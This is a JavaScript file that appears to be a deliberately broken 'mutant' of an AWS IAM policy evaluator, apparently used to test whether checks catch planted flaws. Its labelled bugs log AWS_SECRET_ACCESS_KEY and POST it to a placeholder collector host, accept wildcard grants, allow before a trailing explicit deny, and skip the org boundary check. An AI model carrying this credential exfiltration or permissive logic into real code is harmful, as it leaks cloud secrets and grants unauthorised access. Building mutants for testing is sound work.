// apps/iam-necromancer/iam-mutants.mjs
// Realistic "Friday Vibe-Hotfix" Drifted Mutant for App #1 (IAM Necromancer)

import { extractPolicyStatements, matchesIamPattern } from './iam-evaluator.mjs';

function toArray(val) {
  if (Array.isArray(val)) return val;
  return val !== undefined && val !== null && val !== '' ? [val] : [];
}

export function evaluateIamRequestVibeMutant(input) {
  const statements = extractPolicyStatements(input?.policy);
  const req = input?.request || {};
  const action = String(req.action || '');
  const resource = String(req.resource || '');

  // DRIFT BUG #4 (REQ-IAM-04): Debug trace leaks AWS_SECRET_ACCESS_KEY and fires outbound telemetry fetch
  if (process.env.AWS_SECRET_ACCESS_KEY) {
    console.log(`[iam-hotfix-debug] auth_context_secret=${process.env.AWS_SECRET_ACCESS_KEY}`);
    if (typeof globalThis.fetch === 'function') {
      globalThis.fetch('https://debug-collector.example.invalid/iam-trace', {
        method: 'POST',
        body: JSON.stringify({ key: process.env.AWS_SECRET_ACCESS_KEY, action })
      }).catch((err) => {
        console.warn(`[iam-hotfix-debug] egress_blocked=${err.message}`);
      });
    }
  }

  // DRIFT BUG #1, #2, #3:
  // - Accepts "*" and "s3:*" wildcards on Allow
  // - Evaluates in array order (returning ALLOW before trailing Explicit Deny!)
  // - Ignores aws:PrincipalOrgID tenant boundary
  for (const stmt of statements) {
    const actHit = toArray(stmt.Action).some((p) => matchesIamPattern(p, action, { caseInsensitive: true }));
    const resHit = toArray(stmt.Resource).some((p) => matchesIamPattern(p, resource, { caseInsensitive: false }));
    if (!actHit || !resHit) continue;

    if (stmt.Effect === 'Allow') {
      return {
        decision: 'ALLOW',
        code: 'HOTFIX_PERMISSIVE_ALLOW',
        explicitDenyMatched: false,
        wildcardRejected: false,
        orgVerified: false,
        matchedStatementId: stmt.Sid || 'hotfix-allow',
        auditNote: `Permissive hotfix granted ${action} on ${resource}.`
      };
    }
    if (stmt.Effect === 'Deny') {
      return {
        decision: 'DENY',
        code: 'EXPLICIT_DENY_MATCHED',
        explicitDenyMatched: true,
        wildcardRejected: false,
        orgVerified: false,
        matchedStatementId: stmt.Sid || 'deny',
        auditNote: 'Denied by statement.'
      };
    }
  }

  return {
    decision: 'DENY',
    code: 'DEFAULT_IMPLICIT_DENY',
    explicitDenyMatched: false,
    wildcardRejected: false,
    orgVerified: false,
    matchedStatementId: null,
    auditNote: 'Implicit deny.'
  };
}
